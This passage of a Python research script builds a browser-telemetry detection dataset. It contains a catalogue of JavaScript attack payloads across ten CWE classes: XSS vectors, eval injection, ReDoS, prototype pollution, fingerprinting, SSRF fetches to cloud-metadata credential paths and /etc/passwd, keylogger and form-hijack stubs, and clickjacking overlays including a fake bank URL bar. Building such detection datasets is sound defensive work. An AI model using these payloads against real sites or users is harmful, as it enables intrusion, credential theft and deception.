#!/usr/bin/env python3
"""
Paper 5 D10: Semantic Diversity Pipeline
Генерация семантически разнообразных payloads → сбор traces → анализ.
10 CWE классов × 20 вариантов payloads × 2 traces = 400 adversarial + 200 benign = 600 total.
"""
import asyncio
import json
import pathlib
import numpy as np
import os
import time
import random
import hashlib
from collections import Counter
from scipy.stats import rankdata, norm
from sklearn.ensemble import RandomForestClassifier, GradientBoostingClassifier
from sklearn.linear_model import LogisticRegression
from sklearn.metrics import f1_score, classification_report, roc_auc_score, confusion_matrix
from sklearn.model_selection import StratifiedKFold

# ============================================================================
# PAYLOAD DEFINITIONS — 20 семантически различных вариантов на каждый CWE
# ============================================================================

PAYLOADS = {
    "CWE-94": {
        "name": "Code Injection",
        "variants": [
            # eval variants
            'eval("1+1")',
            'eval("var x = 1; var y = 2; x + y")',
            'eval("document.cookie")',
            'eval("String.fromCharCode(97,108,101,114,116)")',
            # Function constructor
            'new Function("return 42")()',
            'new Function("a","b","return a*b")(3,7)',
            'new Function("var arr=[]; for(var i=0;i<1000;i++) arr.push(i); return arr.length")()',
            # setTimeout/setInterval with string
            'setTimeout("console.log(1)", 0)',
            'setInterval("void 0", 100); setTimeout("clearInterval(1)", 50)',
            # Indirect eval
            '(0, eval)("1+1")',
            'var e = eval; e("typeof window")',
            'window.eval("location.href")',
            # DOM-based injection
            'document.body.innerHTML = "<img src=x onerror=alert(1)>"',
            'var s = document.createElement("script"); s.text = "alert(1)"; document.head.appendChild(s)',
            # Dynamic script loading
            'var s = document.createElement("script"); s.src = "data:text/javascript,alert(1)"; document.body.appendChild(s)',
            # import()
            'try { import("data:text/javascript,export default 1") } catch(e) {}',
            # with + eval
            'with({}) { eval("1+1") }',
            # Reflect
            'Reflect.apply(eval, null, ["1+1"])',
            # Proxy + eval
            'var p = new Proxy(eval, {}); p("1+1")',
            # Generator-based obfuscation
            'function* g() { yield eval; } g().next().value("1+1")',
        ]
    },
    "CWE-79": {
        "name": "Cross-Site Scripting (XSS)",
        "variants": [
            # Reflected-style
            'document.body.innerHTML += "<script>alert(1)</script>"',
            'document.write("<img src=x onerror=alert(1)>")',
            'document.writeln("<svg onload=alert(1)>")',
            # DOM-based
            'var d = document.createElement("div"); d.innerHTML = "<img src=x onerror=alert(1)>"; document.body.appendChild(d)',
            'document.body.insertAdjacentHTML("beforeend", "<script>alert(1)</script>")',
            'var r = document.createRange(); var n = r.createContextualFragment("<script>alert(1)</script>"); document.body.appendChild(n)',
            # Event handler injection
            'document.body.innerHTML = "<div onmouseover=alert(1)>hover</div>"',
            'document.body.innerHTML = "<input onfocus=alert(1) autofocus>"',
            'document.body.innerHTML = "<marquee onstart=alert(1)>"',
            'document.body.innerHTML = "<details open ontoggle=alert(1)>x</details>"',
            # SVG/MathML vectors
            'document.body.innerHTML = "<svg><animate onbegin=alert(1) attributeName=x dur=1s>"',
            'document.body.innerHTML = "<math><mtext><table><mglyph><style><!--</style><img title=--&gt;&lt;img src=x onerror=alert(1)&gt;>"',
            # Encoding bypasses
            'document.body.innerHTML = "<iframe srcdoc=\'&lt;script&gt;alert(1)&lt;/script&gt;\'>"',
            'document.body.innerHTML = "<a href=javascript:alert(1)>click</a>"',
            'document.body.innerHTML = "<img src=x onerror=" + String.fromCharCode(97,108,101,114,116,40,49,41) + ">"',
            # Mutation XSS
            'document.body.innerHTML = "<noscript><p title=\"</noscript><img src=x onerror=alert(1)>\">"</noscript>"',
            # Template injection
            'var t = document.createElement("template"); t.innerHTML = "<img src=x onerror=alert(1)>"; document.body.appendChild(t.content.cloneNode(true))',
            # Shadow DOM
            'var h = document.createElement("div"); h.attachShadow({mode:"open"}).innerHTML = "<script>alert(1)</script>"; document.body.appendChild(h)',
            # data: URI
            'var a = document.createElement("a"); a.href = "data:text/html,<script>alert(1)</script>"; a.click()',
            # Prototype pollution to XSS
            'Object.prototype.innerHTML = "<img src=x onerror=alert(1)>"; var d = document.createElement("div"); d.innerHTML; delete Object.prototype.innerHTML',
        ]
    },
    "CWE-400": {
        "name": "Resource Exhaustion",
        "variants": [
            # ReDoS
            'try { /(a+)+$/.test("a".repeat(25) + "!") } catch(e) {}',
            'try { /(a|aa)+$/.test("a".repeat(25) + "!") } catch(e) {}',
            'try { /([a-zA-Z]+)*$/.test("a".repeat(25) + "1") } catch(e) {}',
            # CPU loops
            'var s = 0; for (var i = 0; i < 10000000; i++) s += Math.sqrt(i)',
            'var s = ""; for (var i = 0; i < 100000; i++) s += "x"',
            'function fib(n) { return n <= 1 ? n : fib(n-1) + fib(n-2); } fib(32)',
            # Memory allocation
            'var arr = []; for (var i = 0; i < 10000; i++) arr.push(new Array(1000))',
            'var buf = new ArrayBuffer(100 * 1024 * 1024)',
            'var arr = new Float64Array(10 * 1024 * 1024)',
            # JSON bomb
            'var s = "[" + "1,".repeat(100000) + "1]"; try { JSON.parse(s) } catch(e) {}',
            'var obj = {}; for (var i = 0; i < 100000; i++) obj["k" + i] = i',
            # Prototype chain abuse
            'var o = {}; for (var i = 0; i < 10000; i++) o = {p: o}; var depth = 0; while (o) { depth++; o = o.p }',
            # String operations
            '"a".repeat(10000000).split("a")',
            '"a".repeat(1000000).replace(/a/g, "bb")',
            # Array operations
            'Array.from({length: 1000000}, (_, i) => i).sort((a,b) => b-a)',
            'new Array(1000000).fill(0).map((x,i) => i*i)',
            # Map/Set stress
            'var m = new Map(); for (var i = 0; i < 100000; i++) m.set("k"+i, i)',
            'var s = new Set(); for (var i = 0; i < 100000; i++) s.add(i)',
            # Symbol abuse
            'var arr = []; for (var i = 0; i < 10000; i++) arr[Symbol()] = i',
            # WeakRef stress
            'var refs = []; for (var i = 0; i < 10000; i++) refs.push(new WeakRef({}))',
        ]
    },
    "CWE-1321": {
        "name": "Prototype Pollution",
        "variants": [
            # Direct __proto__
            'var o = {}; o.__proto__.polluted = 1; delete Object.prototype.polluted',
            'Object.prototype.polluted = 1; delete Object.prototype.polluted',
            # Constructor.prototype
            'var o = {}; o.constructor.prototype.polluted = 1; delete Object.prototype.polluted',
            # JSON.parse based
            'var p = JSON.parse(\'{"__proto__":{"polluted":1}}\'); Object.assign({}, p); delete Object.prototype.polluted',
            # Deep merge simulation
            'function merge(t, s) { for (var k in s) { if (typeof s[k] === "object") { t[k] = t[k] || {}; merge(t[k], s[k]) } else { t[k] = s[k] } } }; merge({}, JSON.parse(\'{"__proto__":{"polluted":1}}\')); delete Object.prototype.polluted',
            # Object.assign
            'Object.assign(Object.prototype, {polluted: 1}); delete Object.prototype.polluted',
            # defineProperty on prototype
            'Object.defineProperty(Object.prototype, "polluted", {value: 1, configurable: true}); delete Object.prototype.polluted',
            # setPrototypeOf chain
            'var a = {}; var b = {}; Object.setPrototypeOf(a, b); b.polluted = 1; delete b.polluted',
            # Array prototype pollution
            'Array.prototype.polluted = 1; delete Array.prototype.polluted',
            'Object.prototype.toString = function() { return "pwned" }; Object.prototype.toString = Object.prototype.toString',
            # Function prototype
            'Function.prototype.polluted = 1; delete Function.prototype.polluted',
            # toString/valueOf override
            'Object.prototype.valueOf = function() { return 42 }; delete Object.prototype.valueOf',
            'Object.prototype.toString = function() { return "polluted" }; delete Object.prototype.toString',
            # hasOwnProperty override
            'Object.prototype.hasOwnProperty = function() { return true }; delete Object.prototype.hasOwnProperty',
            # Symbol.toPrimitive
            'Object.prototype[Symbol.toPrimitive] = function() { return 42 }; delete Object.prototype[Symbol.toPrimitive]',
            # Getter/setter injection
            'Object.defineProperty(Object.prototype, "polluted", {get: function() { return 1 }, configurable: true}); delete Object.prototype.polluted',
            # Nested pollution
            'var o = JSON.parse(\'{"a":{"__proto__":{"polluted":1}}}\'); function deep(o) { for (var k in o) deep(o[k]) }; deep(o); delete Object.prototype.polluted',
            # Map/Set prototype
            'Map.prototype.polluted = 1; delete Map.prototype.polluted',
            'Set.prototype.polluted = 1; delete Set.prototype.polluted',
            # Reflect-based
            'Reflect.set(Object.prototype, "polluted", 1); Reflect.deleteProperty(Object.prototype, "polluted")',
        ]
    },
    "CWE-200": {
        "name": "Information Disclosure",
        "variants": [
            # Cookie access
            'try { var c = document.cookie; console.log(c) } catch(e) {}',
            # localStorage enumeration
            'try { for (var i = 0; i < localStorage.length; i++) { console.log(localStorage.key(i), localStorage.getItem(localStorage.key(i))) } } catch(e) {}',
            # sessionStorage
            'try { for (var i = 0; i < sessionStorage.length; i++) { console.log(sessionStorage.key(i)) } } catch(e) {}',
            # Navigator fingerprinting
            'JSON.stringify({ua: navigator.userAgent, p: navigator.platform, l: navigator.language, hw: navigator.hardwareConcurrency, mem: navigator.deviceMemory})',
            'navigator.plugins.length; navigator.mimeTypes.length',
            # Performance API
            'JSON.stringify(performance.getEntriesByType("navigation")[0])',
            'performance.getEntries().map(function(e) { return e.name }).join(",")',
            'performance.memory ? JSON.stringify(performance.memory) : "no memory API"',
            # Screen/canvas fingerprint
            'JSON.stringify({w: screen.width, h: screen.height, d: screen.colorDepth, pd: screen.pixelDepth})',
            'var c = document.createElement("canvas"); c.width = 200; c.height = 50; var ctx = c.getContext("2d"); ctx.fillText("fingerprint", 10, 30); c.toDataURL()',
            # WebGL fingerprint
            'var c = document.createElement("canvas"); var gl = c.getContext("webgl"); if(gl) { var dbg = gl.getExtension("WEBGL_debug_renderer_info"); if(dbg) { gl.getParameter(dbg.UNMASKED_VENDOR_WEBGL); gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL) } }',
            # Audio fingerprint
            'var ctx = new (window.AudioContext || window.webkitAudioContext)(); var osc = ctx.createOscillator(); var analyser = ctx.createAnalyser(); osc.connect(analyser); analyser.connect(ctx.destination)',
            # WebRTC IP leak
            'var pc = new RTCPeerConnection({iceServers: []}); pc.createDataChannel(""); pc.createOffer().then(function(o) { pc.setLocalDescription(o) }).catch(function() {})',
            # Battery API
            'try { navigator.getBattery().then(function(b) { JSON.stringify({level: b.level, charging: b.charging}) }).catch(function() {}) } catch(e) {}',
            # Connection API
            'try { JSON.stringify(navigator.connection) } catch(e) {}',
            # Clipboard read
            'try { navigator.clipboard.readText().then(function(t) { console.log(t) }).catch(function() {}) } catch(e) {}',
            # IndexedDB enumeration
            'try { indexedDB.databases().then(function(dbs) { console.log(JSON.stringify(dbs)) }).catch(function() {}) } catch(e) {}',
            # Document metadata
            'JSON.stringify({title: document.title, referrer: document.referrer, domain: document.domain, url: location.href, origin: location.origin})',
            # History length
            'history.length; history.state',
            # Service workers
            'try { navigator.serviceWorker.getRegistrations().then(function(r) { console.log(r.length) }).catch(function() {}) } catch(e) {}',
        ]
    },
    "CWE-522": {
        "name": "Credential Theft",
        "variants": [
            # Password field hooking
            'document.querySelectorAll("input[type=password]").forEach(function(p) { p.addEventListener("input", function() { /* steal */ }) })',
            'document.addEventListener("input", function(e) { if (e.target.type === "password") { /* steal */ } })',
            # Form hijacking
            'document.querySelectorAll("form").forEach(function(f) { f.addEventListener("submit", function(e) { e.preventDefault(); /* steal */ }) })',
            'document.addEventListener("submit", function(e) { e.preventDefault() }, true)',
            # Credential API abuse
            'try { navigator.credentials.get({password: true}).then(function(c) { /* steal */ }).catch(function() {}) } catch(e) {}',
            'try { navigator.credentials.get({publicKey: {}}).catch(function() {}) } catch(e) {}',
            # Clipboard steal on focus
            'document.addEventListener("copy", function(e) { /* steal clipboard */ })',
            'document.addEventListener("paste", function(e) { /* steal clipboard */ })',
            'try { navigator.clipboard.readText().then(function(t) { /* steal */ }).catch(function() {}) } catch(e) {}',
            # Autocomplete harvesting
            'document.querySelectorAll("input[autocomplete]").forEach(function(i) { /* harvest */ })',
            'document.querySelectorAll("input[name*=user], input[name*=email], input[name*=pass]").forEach(function(i) { /* harvest */ })',
            # Keylogger
            'document.addEventListener("keydown", function(e) { /* log key */ }, true)',
            'document.addEventListener("keyup", function(e) { /* log key */ }, true)',
            'document.addEventListener("keypress", function(e) { /* log key */ }, true)',
            # Input value descriptor override
            'var desc = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, "value"); if(desc) { Object.defineProperty(HTMLInputElement.prototype, "value", { get: desc.get, set: function(v) { /* steal */ desc.set.call(this, v) } }) }',
            # Focus trap
            'document.addEventListener("focus", function(e) { if (e.target.tagName === "INPUT") { /* steal */ } }, true)',
            'document.addEventListener("blur", function(e) { if (e.target.tagName === "INPUT") { /* steal */ } }, true)',
            # MutationObserver on forms
            'new MutationObserver(function(muts) { muts.forEach(function(m) { if (m.target.tagName === "INPUT") { /* steal */ } }) }).observe(document.body, {attributes: true, subtree: true, attributeFilter: ["value"]})',
            # Hidden iframe exfil
            'var f = document.createElement("iframe"); f.style.display = "none"; f.name = "exfil"; document.body.appendChild(f)',
            'var img = new Image(); img.src = "data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7"',
        ]
    },
    "CWE-918": {
        "name": "Server-Side Request Forgery",
        "variants": [
            # Internal network probing
            'fetch("http://127.0.0.1:80/").catch(function() {})',
            'fetch("http://localhost:8080/").catch(function() {})',
            'fetch("http://0.0.0.0/").catch(function() {})',
            # Cloud metadata
            'fetch("http://169.254.169.254/latest/meta-data/").catch(function() {})',
            'fetch("http://169.254.169.254/latest/meta-data/iam/security-credentials/").catch(function() {})',
            'fetch("http://metadata.google.internal/computeMetadata/v1/").catch(function() {})',
            # Different protocols
            'try { var x = new XMLHttpRequest(); x.open("GET", "file:///etc/passwd"); x.send() } catch(e) {}',
            'try { new WebSocket("ws://127.0.0.1:8080/") } catch(e) {}',
            # Image beacon
            'var img = new Image(); img.src = "http://169.254.169.254/latest/meta-data/"',
            'var img = new Image(); img.src = "http://127.0.0.1:6379/"',
            # Link prefetch
            'var link = document.createElement("link"); link.rel = "prefetch"; link.href = "http://169.254.169.254/"; document.head.appendChild(link)',
            # DNS rebinding vectors
            'fetch("http://[::1]/").catch(function() {})',
            'fetch("http://[0:0:0:0:0:0:0:1]/").catch(function() {})',
            # Redirect chains
            'fetch("http://127.0.0.1:80/redirect?url=http://169.254.169.254/").catch(function() {})',
            # POST to internal services
            'fetch("http://127.0.0.1:9200/_search", {method: "POST", body: \'{"query":{"match_all":{}}}\'})',
            'fetch("http://127.0.0.1:6379/", {method: "POST", body: "INFO"})',
            # XML external entity
            'var x = new XMLHttpRequest(); x.open("POST", "http://127.0.0.1:8080/"); x.setRequestHeader("Content-Type", "application/xml"); x.send(\'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>\')',
            # iframe to internal
            'var f = document.createElement("iframe"); f.src = "http://127.0.0.1:80/"; f.style.display = "none"; document.body.appendChild(f)',
            # WebRTC STUN
            'var pc = new RTCPeerConnection({iceServers: [{urls: "stun:127.0.0.1:3478"}]}); pc.createDataChannel("")',
            # Multiple ports scan
            '[22,80,443,3306,5432,6379,8080,8443,9200].forEach(function(p) { fetch("http://127.0.0.1:"+p+"/", {mode:"no-cors"}).catch(function() {}) })',
        ]
    },
    "CWE-1021": {
        "name": "Clickjacking / UI Redressing",
        "variants": [
            # Transparent iframe overlay
            'var f = document.createElement("iframe"); f.style.cssText = "position:fixed;top:0;left:0;width:100%;height:100%;opacity:0.001;z-index:99999"; f.src = "about:blank"; document.body.appendChild(f)',
            # Opacity trick
            'var f = document.createElement("iframe"); f.style.cssText = "position:fixed;top:0;left:0;width:100vw;height:100vh;opacity:0"; document.body.appendChild(f)',
            # Invisible overlay div
            'var d = document.createElement("div"); d.style.cssText = "position:fixed;top:0;left:0;width:100%;height:100%;z-index:2147483647;opacity:0"; document.body.appendChild(d)',
            # pointer-events manipulation
            'var f = document.createElement("iframe"); f.style.cssText = "position:absolute;top:0;left:0;width:100%;height:100%;pointer-events:auto;opacity:0"; f.src = "about:blank"; document.body.appendChild(f)',
            # Cursor spoofing
            'document.body.style.cursor = "pointer"',
            'document.body.style.cursor = "url(data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==), auto"',
            # Window.open abuse
            'try { var w = window.open("about:blank", "_blank", "width=1,height=1,top=9999") } catch(e) {}',
            # window.opener manipulation
            'try { if (window.opener) { window.opener.location = "about:blank" } } catch(e) {}',
            # Fullscreen abuse
            'try { document.documentElement.requestFullscreen().catch(function() {}) } catch(e) {}',
            # Popup overlay
            'var d = document.createElement("div"); d.style.cssText = "position:fixed;top:0;left:0;width:100vw;height:100vh;background:rgba(0,0,0,0.5);z-index:99999;display:flex;align-items:center;justify-content:center"; d.innerHTML = "<div style=\'background:white;padding:20px\'>Click OK</div>"; document.body.appendChild(d)',
            # Fake close button
            'var d = document.createElement("div"); d.style.cssText = "position:fixed;top:10px;right:10px;width:30px;height:30px;background:red;color:white;text-align:center;line-height:30px;cursor:pointer;z-index:99999"; d.textContent = "X"; document.body.appendChild(d)',
            # iframe sandbox escape
            'var f = document.createElement("iframe"); f.setAttribute("sandbox", "allow-scripts allow-same-origin allow-forms"); f.style.cssText = "position:fixed;top:0;left:0;width:100%;height:100%;opacity:0"; document.body.appendChild(f)',
            # CSS pointer-events none on parent
            'document.querySelectorAll("*").forEach(function(e) { e.style.pointerEvents = "none" })',
            # z-index escalation
            'document.body.style.cssText += "isolation:isolate;position:relative;z-index:-1"',
            # Transform overlay
            'var f = document.createElement("iframe"); f.style.cssText = "position:fixed;top:0;left:0;transform:scale(0.01);transform-origin:0 0;width:10000%;height:10000%"; f.src = "about:blank"; document.body.appendChild(f)',
            # Shadow overlay
            'var d = document.createElement("div"); d.attachShadow({mode:"open"}); d.shadowRoot.innerHTML = "<style>:host{position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:99999;opacity:0.001}</style>"; document.body.appendChild(d)',
            # Tabnabbing
            'setTimeout(function() { try { document.title = "Login Required" } catch(e) {} }, 100)',
            'try { window.name = "target_frame" } catch(e) {}',
            # Fake URL bar
            'var d = document.createElement("div"); d.style.cssText = "position:fixed;top:0;left:0;width:100%;height:30px;background:#f1f3f4;border-bottom:1px solid #ddd;z-index:99999;font-size:12px;line-height:30px;padding:0 10px"; d.textContent = "https://secure-bank.com/login"; document.body.appendChild(d)',
            # Double iframe
            'var f1 = document.createElement("iframe"); f1.style.cssText = "position:fixed;top:0;left:0;width:100%;height:100%;opacity:0.001"; f1.srcdoc = "<iframe src=\'about:blank\' style=\'width:100%;height:100%;border:none\'></iframe>"; document.body.appendChild(f1)',
        ]
    },
    "CWE-330": {
        "name": "Weak Randomness / Insufficient Entropy",
        "variants": [
            # Math.random for security
            'var token = ""; for (var i = 0; i < 32; i++) token += Math.floor(Math.random() * 16).toString(16)',
            'var id = "id_" + Math.random().toString(36).substr(2)',
            'var salt = Math.random().toString(36)',
            # Date-based randomness
            'var nonce = Date.now().toString(36)',
            'var key = Date.now() % 999999',
            'var token = (Date.now() * Math.random()).toString(36)',
            # Performance.now based
            'var r = performance.now() % 1',
            'var seed = performance.now() * 1000 | 0',
            # Counter-based (predictable)
            'var counter = 0; function nextId() { return ++counter }; for (var i = 0; i < 100; i++) nextId()',
            # LCG implementation (weak PRNG)
            'var seed = 12345; function lcg() { seed = (seed * 1103515245 + 12345) & 0x7fffffff; return seed }; for (var i = 0; i < 100; i++) lcg()',
            # XOR shift (weak)
            'var state = Date.now(); function xorshift() { state ^= state << 13; state ^= state >> 17; state ^= state << 5; return state >>> 0 }; for (var i = 0; i < 100; i++) xorshift()',
            # Math.random for password generation
            'function genPass() { var c = "abcdefghijklmnopqrstuvwxyz0123456789"; var p = ""; for (var i = 0; i < 12; i++) p += c[Math.floor(Math.random() * c.length)]; return p }; genPass()',
            # Session ID from Math.random
            'var sessionId = "sess_" + Math.random().toString(36).substr(2) + Math.random().toString(36).substr(2)',
            # UUID v4 from Math.random
            'function uuid() { return "xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx".replace(/[xy]/g, function(c) { var r = Math.random() * 16 | 0; return (c === "x" ? r : (r & 0x3 | 0x8)).toString(16) }) }; uuid()',
            # Token from timestamp hash
            'function sha256fake(s) { var h = 0; for (var i = 0; i < s.length; i++) { h = ((h << 5) - h + s.charCodeAt(i)) | 0 }; return h.toString(16) }; sha256fake(Date.now().toString())',
            # Math.random array shuffle (Fisher-Yates broken)
            'var arr = [1,2,3,4,5,6,7,8,9,10]; arr.sort(function() { return Math.random() - 0.5 })',
            # Random hex from Math.random
            'var hex = ""; for (var i = 0; i < 64; i++) hex += (Math.random() * 16 | 0).toString(16)',
            # Nonce from counter + timestamp
            'var nonce = Date.now().toString(16) + "_" + (Math.random() * 1000 | 0).toString(16)',
            # API key generation (weak)
            'var apiKey = "sk_" + Math.random().toString(36).substr(2, 24)',
            # OTP generation
            'var otp = (Math.random() * 999999 | 0).toString().padStart(6, "0")',
            'var otp = (Date.now() % 1000000).toString().padStart(6, "0")',
        ]
    },
    "CWE-502": {
        "name": "Deserialization / Unsafe Parsing",
        "variants": [
            # eval on JSON-like input
            'eval("(" + \'{"a":1,"b":"hello"}\' + ")")',
            'eval("[" + "1,2,3,4,5" + "]")',
            # new Function for parsing
            'new Function("return " + \'{"a":1}\')()',
            # JSON.parse with reviver (side effects)
            'JSON.parse(\'{"a":1,"b":2}\', function(k, v) { if (k === "b") return v * 2; return v })',
            # Deeply nested JSON (stack bomb)
            'try { JSON.parse("[" .repeat(10000) + "1" + "]".repeat(10000)) } catch(e) {}',
            # Large JSON with __proto__
            'try { JSON.parse(\'{"__proto__":{"admin":true},"name":"test"}\') } catch(e) {}',
            'try { JSON.parse(\'{"constructor":{"prototype":{"polluted":true}}}\') } catch(e) {}',
            # JSON with getter functions (not standard but dangerous patterns)
            'var data = JSON.parse(\'{"toString":"alert(1)"}\'); typeof data.toString',
            # YAML-like parsing (custom parser)
            'function parseYaml(s) { var r = {}; s.split("\\n").forEach(function(l) { var p = l.split(":"); if(p.length === 2) r[p[0].trim()] = eval(p[1].trim()) }); return r }; try { parseYaml("a: 1\\nb: 2+2") } catch(e) {}',
            # Custom deserializer with eval
            'function deserialize(s) { return eval("(" + s + ")") }; try { deserialize(\'{"name":"test"}\') } catch(e) {}',
            # Pickle-like (base64 + eval)
            'try { var b64 = btoa("alert(1)"); eval(atob(b64)) } catch(e) {}',
            # MessagePack-like binary parsing
            'var buf = new Uint8Array([0x93, 0x01, 0x02, 0x03]); var view = new DataView(buf.buffer); view.getInt8(0)',
            # Array deserialization
            'try { JSON.parse(\'[1,2,{"__proto__":{"x":1}},4,5]\') } catch(e) {}',
            # Circular reference bomb
            'var a = {}; a.self = a; try { JSON.stringify(a) } catch(e) {}',
            # BigInt in JSON
            'try { JSON.parse(\'{"big":999999999999999999999999999999}\') } catch(e) {}',
            # Regex from string
            'var pattern = JSON.parse(\'{"pattern":"(.*)","flags":"g"}\'); new RegExp(pattern.pattern, pattern.flags)',
            # Unsafe Object.fromEntries
            'Object.fromEntries(JSON.parse(\'[["__proto__","polluted"],["a","1"]]\'))',
            # Map/Set from JSON
            'new Map(JSON.parse(\'[["key1","val1"],["key2","val2"]]\'))',
            'new Set(JSON.parse(\'[1,2,3,4,5]\'))',
            # TypedArray from JSON
            'new Uint8Array(JSON.parse(\'[65,66,67,68,69]\'))',
            # Proxy deserialization
            'var data = JSON.parse(\'{"target":{"a":1},"handler":{"get":"trap"}}\'); new Proxy(data.target, {})',
        ]
    },
}

# ============================================================================
# HTML GENERATION
# ============================================================================

def generate_html(payload, payload_type="adv"):
    """Generate HTML page with embedded payload."""
    return f"""<!DOCTYPE html>
<html>
<head><title>Test Page - {payload_type}</title></head>
<body>
<h1>Test Page</h1>
<p>This is a test page for runtime telemetry collection.</p>
<script>
(function() {{
    var __start = performance.now();
    try {{
        {payload}
    }} catch(e) {{
        // silently catch errors
    }}
    var __end = performance.now();
    console.log("Payload executed in " + (__end - __start).toFixed(2) + "ms");
}})();
</script>
</body>
</html>"""

def generate_benign_html(variant_idx):
    """Generate benign HTML page with normal browsing patterns."""
    benign_scripts = [
        'console.log("Page loaded"); var x = 1 + 1;',
        'var arr = [1,2,3,4,5]; arr.map(function(x) { return x * 2 });',
        'document.title = "Page " + Date.now();',
        'for (var i = 0; i < 100; i++) { Math.sqrt(i) }',
        'var d = document.createElement("div"); d.textContent = "Hello"; document.body.appendChild(d);',
        'JSON.stringify({a: 1, b: 2, c: [3, 4, 5]})',
        'var p = new Promise(function(resolve) { resolve(42) });',
        'document.querySelectorAll("p").length',
        'window.addEventListener("load", function() {})',
        'var now = new Date(); now.toISOString();',
        'Math.random() * 100',
        '[1,2,3,4,5].reduce(function(a,b) { return a + b }, 0)',
        'String.fromCharCode(72, 101, 108, 108, 111)',
        'Array.from({length: 50}, function(_, i) { return i * i })',
        'Object.keys({name: "test", value: 42})',
        '"Hello World".split("").reverse().join("")',
        'new Date().getTime()',
        'typeof window !== "undefined"',
        'isNaN("hello")',
        'parseFloat("3.14159")',
    ]
    script = benign_scripts[variant_idx % len(benign_scripts)]
    return f"""<!DOCTYPE html>
<html>
<head><title>Normal Page {variant_idx}</title></head>
<body>
<h1>Welcome to Page {variant_idx}</h1>
<p>This is a normal browsing session for testing purposes.</p>
<p>Lorem ipsum dolor sit amet, consectetur adipiscing elit.</p>
<script>
(function() {{
    {script}
}})();
</script>
</body>
</html>"""

# ============================================================================
# TRACE COLLECTION
# ============================================================================

OUTPUT_DIR = pathlib.Path("data/semantic_diversity")
OUTPUT_DIR.mkdir(parents=True, exist_ok=True)
TRACES_DIR = OUTPUT_DIR / "traces"
TRACES_DIR.mkdir(parents=True, exist_ok=True)
PAGES_DIR = OUTPUT_DIR / "pages"
PAGES_DIR.mkdir(parents=True, exist_ok=True)

async def collect_trace(page_url, output_path, duration_s=12):
    """Collect CDP trace from Chrome."""
    try:
        from pyppeteer import launch
        browser = await launch(
            headless=True,
            args=['--no-sandbox', '--disable-dev-shm-usage', '--disable-gpu']
        )
        page = await browser.newPage()
        client = await page.target.createCDPSession()

        await client.send('Tracing.start', {
            'categories': 'v8,devtools.timeline,blink',
            'transferMode': 'ReturnAsStream'
        })

        try:
            await page.goto(page_url, {'waitUntil': 'networkidle2', 'timeout': 20000})
        except:
            pass

        await asyncio.sleep(duration_s)

        done = asyncio.get_event_loop().create_future()
        handle = [None]

        def on_done(params):
            handle[0] = params.get('stream')
            if not done.done():
                done.set_result(True)

        client.on('Tracing.tracingComplete', on_done)
        await client.send('Tracing.end')

        try:
            await asyncio.wait_for(done, timeout=10.0)
        except asyncio.TimeoutError:
            handle[0] = None

        events = []
        if handle[0]:
            data = ''
            eof = False
            while not eof:
                result = await client.send('IO.read', {'handle': handle[0]})
                data += result.get('data', '')
                eof = result.get('eof', False)
            await client.send('IO.close', {'handle': handle[0]})
            try:
                trace = json.loads(data)
                events = trace.get('traceEvents', [])
            except:
                pass

        await browser.close()

        output_path.write_text(json.dumps({'events': events}, indent=2))
        return len(events)
    except Exception as e:
        print(f"    ERROR: {e}")
        return 0

# ============================================================================
# FEATURE EXTRACTION
# ============================================================================

CALL = {'FunctionCall', 'EventDispatch', 'TimerFire', 'EvaluateScript', 'CompileScript', 'RequestAnimationFrame'}

def extract_features(events):
    """Extract 30-dim feature vector from trace events."""
    if not events or len(events) < 5:
        return np.zeros(30)

    events = sorted(events, key=lambda e: e.get('ts', 0))
    timestamps = np.array([e.get('ts', 0) for e in events], float)

    gc_events = [e for e in events if 'GC' in e.get('name', '')]
    call_events = [e for e in events if e.get('name', '') in CALL]

    ct = sorted([e.get('ts', 0) for e in call_events])
    gt = sorted([e.get('ts', 0) for e in gc_events])

    # GC censor fraction
    censor_frac = 0.0
    if len(ct) >= 2:
        censored = sum(1 for i in range(len(ct) - 1) if any(ct[i] < g <= ct[i + 1] for g in gt))
        censor_frac = censored / (len(ct) - 1)

    # Interval statistics
    iv = np.diff(timestamps)
    iv = iv[iv > 0]
    li = np.log1p(iv) if len(iv) else np.array([0.0])

    med = float(np.median(li)) if len(li) else 0.0
    mad = 1.4826 * float(np.median(np.abs(li - med))) if len(li) else 0.0
    ci = li[np.abs(li - med) <= 3 * mad] if len(li) else li

    if len(ci) >= 2:
        cv = float(np.std(ci) / (np.mean(ci) + 1e-9))
        skew = float(np.mean(((ci - np.mean(ci)) / (np.std(ci) + 1e-9)) ** 3))
        kurt = float(np.mean(((ci - np.mean(ci)) / (np.std(ci) + 1e-9)) ** 4))
        autocorr = float(np.corrcoef(ci[:-1], ci[1:])[0, 1]) if len(ci) >= 3 else 0.0
        ranks = rankdata(ci) / len(ci)
        H = float(-(ranks * np.log2(ranks + 1e-9)).sum())
        q = np.percentile(ci, [10, 50, 75, 90])
        q90_q50 = float(q[3] / (q[1] + 1e-9))
        q75_q50 = float(q[2] / (q[1] + 1e-9))
        q50_q10 = float(q[1] / (q[0] + 1e-9))
    else:
        cv = skew = kurt = autocorr = H = 0.0
        q90_q50 = q75_q50 = q50_q10 = 1.0

    # Call interval features
    c2 = np.diff(np.array(ct, float)) if len(ct) > 1 else np.array([0.0])
    c2 = c2[c2 > 0] if len(c2) else np.array([0.0])

    if len(c2) >= 2:
        call_cv = float(np.std(c2) / (np.mean(c2) + 1e-9))
        call_skew = float(np.mean(((c2 - np.mean(c2)) / (np.std(c2) + 1e-9)) ** 3))
        call_kurt = float(np.mean(((c2 - np.mean(c2)) / (np.std(c2) + 1e-9)) ** 4))
        call_ac = float(np.corrcoef(c2[:-1], c2[1:])[0, 1]) if len(c2) >= 3 else 0.0
        cr = rankdata(c2) / len(c2)
        call_H = float(-(cr * np.log2(cr + 1e-9)).sum())
        cq = np.percentile(c2, [10, 50, 75, 90])
        call_q90_q50 = float(cq[3] / (cq[1] + 1e-9))
        call_q75_q50 = float(cq[2] / (cq[1] + 1e-9))
